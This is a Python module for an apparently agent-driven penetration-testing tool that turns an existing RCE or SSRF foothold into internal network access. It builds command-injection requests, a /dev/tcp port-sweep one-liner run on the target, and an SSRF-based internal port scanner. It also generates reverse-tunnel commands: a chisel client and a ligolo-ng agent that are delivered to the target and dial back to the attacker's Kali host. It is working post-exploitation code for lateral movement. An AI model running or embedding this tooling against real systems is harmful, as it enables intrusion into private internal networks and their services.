"""Pure-Python deep-pivot engine. No I/O of its own — HTTP sender / Kali runner are
injected, so the whole thing is unit-testable with stubs.

Terminology
-----------
*Foothold* — the primitive the agent already has on/through the target:
  - ``http_cmd``  : an HTTP request that runs an arbitrary shell command on the target
                    and returns its stdout (RCE via injection, SSTI, deserialization,
                    Postgres ``COPY TO PROGRAM``, …). Placeholder ``{{CMD}}``.
  - ``http_ssrf`` : an HTTP request that makes the TARGET fetch an attacker-chosen
                    internal URL and returns the result (SSRF). Placeholders ``{{URL}}``,
                    ``{{TARGET}}`` (= host:port), ``{{HOST}}``, ``{{PORT}}``.

The ``request`` dict is ``{method, url, headers, body}`` with placeholders anywhere.
Values substituted into the ``url`` field are URL-encoded; headers/body are raw.
"""
from __future__ import annotations

import re
import json
import time
from dataclasses import dataclass, field
from urllib.parse import quote

# A compact, high-signal internal service port set (scan breadth without a 1000-port
# sweep through a slow foothold/SSRF channel).
DEFAULT_INTERNAL_PORTS = (
    22, 80, 443, 445, 1433, 2375, 3306, 3389, 5000, 5432,
    6379, 8000, 8080, 8443, 9000, 9200, 11211, 27017,
)

# Smith's OWN pentest Docker networks. A DIRECT Kali scan of a target-claimed-internal
# address in these ranges hits Kali's own neighbour (the bogus 172.20.0.2:5000 the
# investigation caught). Every pivot class here probes THROUGH the target/tunnel, so the
# collision can't occur — but we still FLAG an overlap so the operator understands a host
# in this range resolves remotely, not on Kali's bridge.
LOCAL_COLLISION_NETS = ("172.19.", "172.20.")

_HOST_RE = re.compile(r"^(?:\d{1,3}(?:\.\d{1,3}){3}|[A-Za-z0-9_][A-Za-z0-9_.-]{0,253})$")
_PLACEHOLDER_RE = re.compile(r"\{\{\s*([A-Z_]+)\s*\}\}")


def host_in_collision_net(host: str) -> bool:
    """True when ``host`` sits in smith's own Docker ranges (advisory flag only)."""
    h = (host or "").split(":", 1)[0]
    return any(h.startswith(n) for n in LOCAL_COLLISION_NETS)


def _valid_host(h: str) -> bool:
    return bool(_HOST_RE.match((h or "").strip()))


def _valid_port(p) -> bool:
    try:
        return 0 < int(p) < 65536
    except (TypeError, ValueError):
        return False


# ── Foothold model ──────────────────────────────────────────────────────────────

@dataclass
class Foothold:
    kind: str                                   # "http_cmd" | "http_ssrf"
    request: dict = field(default_factory=dict)  # {method,url,headers,body} w/ placeholders
    extract: str | None = None                   # optional regex: pull stdout from the body

    def placeholders(self) -> set[str]:
        blob = " ".join([
            str(self.request.get("url", "")),
            str(self.request.get("body", "")),
            " ".join(f"{k}:{v}" for k, v in (self.request.get("headers") or {}).items()),
        ])
        return set(_PLACEHOLDER_RE.findall(blob))


def parse_foothold(d: dict) -> Foothold:
    """Validate and build a Foothold from the tool options. Raises ValueError with a
    concrete, fixable message — never a bare KeyError into the hot path."""
    if not isinstance(d, dict):
        raise ValueError("foothold must be an object {kind, request:{method,url,headers,body}}")
    kind = (d.get("kind") or "").strip().lower()
    if kind not in ("http_cmd", "http_ssrf"):
        raise ValueError("foothold.kind must be 'http_cmd' (RCE) or 'http_ssrf' (SSRF)")
    request = d.get("request")
    if not isinstance(request, dict) or not request.get("url"):
        raise ValueError("foothold.request must be an object with at least a 'url'")
    fh = Foothold(
        kind=kind,
        request={
            "method": (request.get("method") or "GET").upper(),
            "url": str(request["url"]),
            "headers": dict(request.get("headers") or {}),
            "body": request.get("body"),
        },
        extract=d.get("extract"),
    )
    ph = fh.placeholders()
    if kind == "http_cmd" and "CMD" not in ph:
        raise ValueError("http_cmd foothold.request must contain the {{CMD}} placeholder "
                         "somewhere (url/headers/body) — that is where the shell command is injected")
    if kind == "http_ssrf" and not (ph & {"URL", "TARGET", "HOST"}):
        raise ValueError("http_ssrf foothold.request must contain {{URL}} (or {{TARGET}}/{{HOST}}) "
                         "— that is where the internal address the target fetches is injected")
    return fh


# ── Placeholder substitution ──────────────────────────────────────────────────────

def _subst(template: str, mapping: dict, *, encode: str | None = None) -> str:
    """Substitute ``{{KEY}}`` placeholders, encoding each injected VALUE for the slot it
    lands in: ``url`` = percent-encode; ``json`` = JSON-string-escape (keeps the body valid
    JSON); ``form`` = percent-encode (so ``&``/``=``/space in a payload don't collide with
    x-www-form-urlencoded field separators — the bug a raw command with ``2>&1 & echo`` hit);
    ``None`` = raw."""
    def repl(m):
        key = m.group(1)
        if key not in mapping:
            return m.group(0)
        val = str(mapping[key])
        if encode in ("url", "form"):
            return quote(val, safe="")
        if encode == "json":
            return json.dumps(val)[1:-1]   # escape, keep it inside the template's quotes
        return val
    return _PLACEHOLDER_RE.sub(repl, template or "")


def _body_encoding(headers: dict) -> str | None:
    """Pick the body substitution encoding from Content-Type (form/json), else raw."""
    ct = ""
    for k, v in (headers or {}).items():
        if str(k).lower() == "content-type":
            ct = str(v).lower()
            break
    if "x-www-form-urlencoded" in ct:
        return "form"
    if "json" in ct:
        return "json"
    return None


def render_request(request: dict, mapping: dict) -> dict:
    """Return a concrete ``{method,url,headers,body}`` with placeholders substituted. The URL
    field is always percent-encoded; the body is encoded per its Content-Type (form → percent,
    json → JSON-escape, else raw) so an injected ``{{CMD}}``/``{{URL}}`` can't break the body's
    own framing; headers are substituted raw."""
    headers = {k: _subst(str(v), mapping, encode=None)
               for k, v in (request.get("headers") or {}).items()}
    body = request.get("body")
    if isinstance(body, str):
        body = _subst(body, mapping, encode=_body_encoding(request.get("headers") or {}))
    return {
        "method": request.get("method", "GET"),
        "url": _subst(request.get("url", ""), mapping, encode="url"),
        "headers": headers,
        "body": body,
    }


def _extract_stdout(body: str, extract: str | None) -> str:
    """Pull the command's stdout out of the response body. With an ``extract`` regex,
    return the first capture group (or whole match); else the whole body."""
    if not extract:
        return body or ""
    try:
        m = re.search(extract, body or "", re.DOTALL)
    except re.error:
        return body or ""
    if not m:
        return ""
    return m.group(1) if m.groups() else m.group(0)


async def _timed_send(sender, req: dict, timeout_s: int) -> dict:
    """Call the injected sender and stamp ``elapsed`` (seconds). The sender must accept
    (method, url, headers, body, timeout_s) and return {status, headers, body, error?}."""
    t0 = time.perf_counter()
    resp = await sender(
        method=req.get("method", "GET"),
        url=req.get("url", ""),
        headers=req.get("headers") or {},
        body=req.get("body"),
        timeout_s=timeout_s,
    )
    if not isinstance(resp, dict):
        resp = {"status": 0, "body": "", "error": "sender returned non-dict"}
    resp.setdefault("elapsed", round(time.perf_counter() - t0, 3))
    return resp


# ── Class-1/2 primitive: run a command through a cmd-foothold ──────────────────────

async def exec_cmd(foothold: Foothold, cmd: str, *, sender, timeout_s: int = 20) -> dict:
    """Run a single shell ``cmd`` through an ``http_cmd`` foothold and return
    ``{cmd, status, elapsed, stdout, raw_body, error}``. Fail-soft."""
    if foothold.kind != "http_cmd":
        raise ValueError("exec_cmd requires an http_cmd foothold")
    req = render_request(foothold.request, {"CMD": cmd})
    resp = await _timed_send(sender, req, timeout_s)
    body = resp.get("body") or ""
    return {
        "cmd": cmd,
        "status": resp.get("status", 0),
        "elapsed": resp.get("elapsed"),
        "stdout": _extract_stdout(body, foothold.extract),
        "raw_body": body[:8000],
        "error": resp.get("error"),
    }


# ── Class 2: egress-filtered blind recon THROUGH the command primitive ─────────────

def build_blind_recon_cmd(hosts, ports, *, per_timeout: int = 2) -> str:
    """One portable bash one-liner that TCP-probes host×port on the target side using
    ``/dev/tcp`` and emits unambiguous markers we can parse out of noisy RCE output.

    ``timeout`` exit 124 == connect timed out (filtered / host down); exit 0 == open;
    anything else == connection refused (a TCP RST — the host is UP and routable from the
    foothold, which still proves network reach for pivot mapping)."""
    hs = [h for h in hosts if _valid_host(h)]
    ps = [str(int(p)) for p in ports if _valid_port(p)]
    if not hs or not ps:
        raise ValueError("blind_recon needs at least one valid host and port")
    host_list = " ".join(hs)
    port_list = " ".join(ps)
    return (
        f"for h in {host_list}; do for p in {port_list}; do "
        f"timeout {int(per_timeout)} bash -c \": </dev/tcp/$h/$p\" 2>/dev/null; rc=$?; "
        f'if [ "$rc" = 0 ]; then echo "PIVOTOPEN $h:$p"; '
        f'elif [ "$rc" = 124 ]; then echo "PIVOTTIMEOUT $h:$p"; '
        f'else echo "PIVOTREFUSED $h:$p"; fi; done; done'
    )


_MARK_RE = re.compile(r"PIVOT(OPEN|REFUSED|TIMEOUT)\s+([^\s:]+):(\d+)")


def parse_blind_recon(stdout: str) -> dict:
    """Parse the marker lines into ``{host: {open:[], refused:[], timeout:[], reached:bool}}``.
    ``reached`` is True when ANY probe to the host came back OPEN or REFUSED (proof the host
    is routable from the foothold); all-TIMEOUT ⇒ reached False (documented dead-end)."""
    out: dict[str, dict] = {}
    for kind, host, port in _MARK_RE.findall(stdout or ""):
        rec = out.setdefault(host, {"open": [], "refused": [], "timeout": []})
        rec[{"OPEN": "open", "REFUSED": "refused", "TIMEOUT": "timeout"}[kind]].append(int(port))
    for host, rec in out.items():
        rec["reached"] = bool(rec["open"] or rec["refused"])
    return out


async def blind_recon(foothold: Foothold, hosts, ports=None, *, sender, timeout_s: int = 60,
                      per_timeout: int = 2) -> dict:
    """Class 2: sweep ``hosts`` × ``ports`` through the command foothold, parse the result.
    Returns ``{command, exec: <exec_cmd result>, results: {host: {...}}}``."""
    ports = list(ports or DEFAULT_INTERNAL_PORTS)
    command = build_blind_recon_cmd(hosts, ports, per_timeout=per_timeout)
    ex = await exec_cmd(foothold, command, sender=sender, timeout_s=timeout_s)
    return {"command": command, "exec": ex, "results": parse_blind_recon(ex.get("stdout", ""))}


# ── Class 3: SSRF-as-internal-scanner ──────────────────────────────────────────────

_SSRF_CLOSED_MARKERS = (
    "connection refused", "refused", "could not connect", "no route to host",
    "connection reset", "econnrefused", "failed to connect", "actively refused",
)
_SSRF_FILTERED_MARKERS = (
    "timed out", "timeout", "etimedout", "operation timed out", "timeout exceeded",
)


def classify_ssrf(resp: dict, *, timeout_s: int, baseline: dict | None = None) -> str:
    """Classify one SSRF probe response → ``open`` | ``closed`` | ``filtered`` | ``error``.

    ``open``     — the target reached an internal service and got an answer.
    ``closed``   — the target got a TCP RST (host UP, port closed) — still a network reach.
    ``filtered`` — the fetch timed out (no RST) — port filtered or host down from the target.
    ``error``    — the probe itself failed (our template / transport), not a signal.

    With a ``baseline`` response (a probe to a KNOWN-CLOSED host:port), a reply whose
    status matches and whose body length is within 10% is treated as ``closed`` — the
    differential kills a reflecting wrapper that returns 200 for everything."""
    err = (resp.get("error") or "").lower()
    body = (resp.get("body") or "")
    status = resp.get("status") or 0
    elapsed = resp.get("elapsed") or 0
    text = err + " " + body[:2000].lower()

    if any(m in text for m in _SSRF_FILTERED_MARKERS) or elapsed >= max(1.0, timeout_s * 0.9):
        return "filtered"
    if any(m in text for m in _SSRF_CLOSED_MARKERS):
        return "closed"
    if baseline:
        b_status = baseline.get("status") or 0
        b_len = len(baseline.get("body") or "")
        if status and status == b_status and b_len and abs(len(body) - b_len) <= max(1, b_len // 10):
            return "closed"
    if status and status != 0:
        return "open"
    if body:
        return "open"
    return "error"


async def ssrf_scan(foothold: Foothold, hosts, ports=None, *, sender, timeout_s: int = 15,
                    baseline_hostport: tuple | None = None) -> dict:
    """Class 3: drive the SSRF foothold as a port scanner over ``hosts`` × ``ports``.

    Returns ``{results: {host: {open:[], closed:[], filtered:[], error:[], reached:bool}},
    baseline: {...}|None, probes: N}``. A host is ``reached`` when any port classified
    open/closed; all-filtered ⇒ reached False."""
    if foothold.kind != "http_ssrf":
        raise ValueError("ssrf_scan requires an http_ssrf foothold")
    ports = list(ports or DEFAULT_INTERNAL_PORTS)

    baseline = None
    if baseline_hostport:
        bh, bp = baseline_hostport
        b_req = render_request(foothold.request, _ssrf_mapping(bh, bp))
        baseline = await _timed_send(sender, b_req, timeout_s)

    results: dict[str, dict] = {}
    probes = 0
    for host in hosts:
        if not _valid_host(host):
            continue
        rec = results.setdefault(host, {"open": [], "closed": [], "filtered": [], "error": []})
        for port in ports:
            if not _valid_port(port):
                continue
            req = render_request(foothold.request, _ssrf_mapping(host, port))
            resp = await _timed_send(sender, req, timeout_s)
            probes += 1
            verdict = classify_ssrf(resp, timeout_s=timeout_s, baseline=baseline)
            rec[verdict].append(int(port))
    for host, rec in results.items():
        rec["reached"] = bool(rec["open"] or rec["closed"])
    return {"results": results, "baseline": baseline, "probes": probes}


def _ssrf_mapping(host: str, port) -> dict:
    target = f"{host}:{port}"
    # NOSONAR S5332 — intentional: this is the default SSRF probe URL the engine makes the
    # TARGET fetch against an INTERNAL service; the http:// scheme is part of the attack payload,
    # not an insecure transport choice of ours. Internal services are overwhelmingly plain HTTP
    # and callers override {{URL}} as needed.
    return {"HOST": host, "PORT": str(port), "TARGET": target, "URL": f"http://{target}/"}  # NOSONAR S5332


# ── Class 1: reverse SOCKS tunnel command generators ────────────────────────────────

def chisel_server_cmd(server_port: int = 8080, socks_port: int = 1080) -> str:
    """chisel server (runs in Kali): reverse mode opens the SOCKS5 listener on THIS host
    (Kali) when the client requests ``R:...:socks`` — that is the proxy you then scan through."""
    # `< /dev/null` is REQUIRED, not cosmetic: a backgrounded process that inherits the
    # command-channel's stdin keeps that pipe open, so the Kali command server blocks on
    # read and every later command returns "[no output]" (the wedge the live test hit).
    return (f"nohup chisel server -p {int(server_port)} --reverse "
            f"< /dev/null > /tmp/pivot_chisel_srv_{int(server_port)}.log 2>&1 & echo PIVOT_SRV_PID $!")


def chisel_client_cmd(callback: str, server_port: int = 8080, socks_port: int = 1080) -> str:
    """chisel client (delivered to the TARGET through the foothold): dials back to Kali at
    ``callback`` and reverse-forwards a SOCKS5 proxy onto Kali's ``socks_port``."""
    cb = callback.split(":", 1)[0]
    # `< /dev/null` detaches stdin so the foothold's exec channel isn't held open by the
    # backgrounded client (same wedge as the server; see chisel_server_cmd).
    return (f"nohup chisel client {cb}:{int(server_port)} R:{int(socks_port)}:socks "
            f"< /dev/null > /dev/null 2>&1 & echo PIVOT_CLIENT_LAUNCHED")


def ligolo_commands(callback: str, listen_port: int = 11601) -> dict:
    """ligolo-ng is the TUN-based alternative (faster, but needs an interface + route on
    Kali). Returned as ready-to-run strings for the operator/agent; ligolo is NOT driven
    end-to-end here because the TUN/route setup is environment-specific and can't be
    verified blind the way a chisel SOCKS port can."""
    cb = callback.split(":", 1)[0]
    return {
        "kali_setup": ("sudo ip tuntap add user root mode tun ligolo; sudo ip link set ligolo up; "
                       f"nohup ligolo-proxy -selfcert -laddr 0.0.0.0:{int(listen_port)} "
                       "> /tmp/pivot_ligolo.log 2>&1 & echo PIVOT_LIGOLO_UP"),
        "target_agent": f"nohup ligolo-agent -connect {cb}:{int(listen_port)} -ignore-cert "
                        "> /dev/null 2>&1 & echo PIVOT_LIGOLO_AGENT",
        "note": ("In the ligolo session: `session` → select the agent, then "
                 "`start`; add a route on Kali for the internal CIDR "
                 "(`sudo ip route add <cidr> dev ligolo`) and scan the hosts directly."),
    }


_SRV_PID_RE = re.compile(r"PIVOT_SRV_PID\s+(\d+)")


async def tunnel_up(foothold: Foothold, *, kali_runner, sender, callback: str,
                    transport: str = "chisel", server_port: int = 8080, socks_port: int = 1080,
                    timeout_s: int = 30) -> dict:
    """Class 1 orchestration (chisel): start the server in Kali, deliver the client through
    the cmd-foothold, then POLL Kali until the SOCKS port is actually listening.

    Injected: ``kali_runner`` (async ``(command, timeout=...) -> str``) and ``sender`` (for
    the foothold exec). Returns ``{ok, proxy, transport, server, client, verify, commands}``.
    ``ok`` only True once the SOCKS listener is confirmed live — never a hopeful assumption."""
    if foothold.kind != "http_cmd":
        raise ValueError("tunnel_up requires an http_cmd foothold (to launch the client on the target)")
    if not callback:
        raise ValueError("tunnel_up needs callback=<host[:port] the TARGET can reach Kali at>. "
                         "A reverse tunnel requires the target to dial back; supply the Kali-reachable "
                         "address (on a shared lab network, Kali's IP there; for a remote target, a "
                         "public/forwarded address).")
    transport = (transport or "chisel").lower()
    commands = {
        "server": chisel_server_cmd(server_port, socks_port),
        "client": chisel_client_cmd(callback, server_port, socks_port),
    }
    if transport == "ligolo":
        # ligolo isn't verifiable blind — hand back the recipe and don't claim success.
        return {"ok": False, "transport": "ligolo", "proxy": None,
                "commands": ligolo_commands(callback),
                "note": "ligolo returned as a recipe; use transport='chisel' for end-to-end stand-up."}

    proxy = f"socks5://127.0.0.1:{int(socks_port)}"
    # 1) server in Kali (background)
    server_out = await kali_runner(commands["server"], timeout=20)
    srv_pid = (_SRV_PID_RE.search(server_out or "") or [None, None])[1]
    # 2) client on the target via the foothold
    client_ex = await exec_cmd(foothold, commands["client"], sender=sender, timeout_s=timeout_s)
    # 3) poll Kali until the SOCKS port is LISTENING (proof, not hope)
    verify = await _poll_socks(kali_runner, socks_port, timeout_s=timeout_s)
    return {
        "ok": verify.get("listening", False),
        "transport": "chisel",
        "proxy": proxy if verify.get("listening") else None,
        "server": {"pid": srv_pid, "output": (server_out or "")[:2000]},
        "client": {"launched": "PIVOT_CLIENT_LAUNCHED" in (client_ex.get("stdout", "") or ""),
                   "exec": client_ex},
        "verify": verify,
        "commands": commands,
    }


async def _poll_socks(kali_runner, socks_port: int, *, timeout_s: int = 30,
                      interval: float = 2.0) -> dict:
    """Poll Kali's ``ss`` for a LISTEN on ``socks_port``. Returns {listening, attempts, last}."""
    import asyncio
    attempts = 0
    deadline = time.monotonic() + max(4, timeout_s)
    probe = (f"ss -ltn 2>/dev/null | grep -E '[:.]{int(socks_port)}\\b' "
             f"&& echo PIVOT_SOCKS_UP || echo PIVOT_SOCKS_DOWN")
    last = ""
    while time.monotonic() < deadline:
        attempts += 1
        last = await kali_runner(probe, timeout=15) or ""
        if "PIVOT_SOCKS_UP" in last:
            return {"listening": True, "attempts": attempts, "last": last[:500]}
        await asyncio.sleep(interval)
    return {"listening": False, "attempts": attempts, "last": last[:500]}


def chisel_teardown_cmd(server_port: int = 8080) -> str:
    """Kill the chisel server in Kali. The pattern is ANCHORED (``^chisel``) so ``pkill -f``
    does NOT match the teardown command's OWN shell/pkill cmdline — which contains the words
    'chisel server -p <port>' and would otherwise make pkill kill itself before the echo (the
    self-match that returned no confirmation in the live test). Killing the server drops the
    reverse SOCKS listener it holds; the target-side client dies with the link."""
    return (f"pkill -f '^chisel server -p {int(server_port)}' 2>/dev/null; "
            f"echo PIVOT_TEARDOWN_DONE")


async def tunnel_down(*, kali_runner, server_port: int = 8080, socks_port: int = 1080) -> dict:
    """Best-effort teardown of the chisel server (and its SOCKS listener) in Kali. The
    target-side client dies when the server does. Fail-soft — teardown never raises."""
    try:
        out = await kali_runner(chisel_teardown_cmd(server_port), timeout=15)
    except Exception as exc:  # noqa: BLE001 — teardown is always fail-soft
        return {"ok": False, "error": str(exc)}
    return {"ok": "PIVOT_TEARDOWN_DONE" in (out or ""), "output": (out or "")[:1000]}
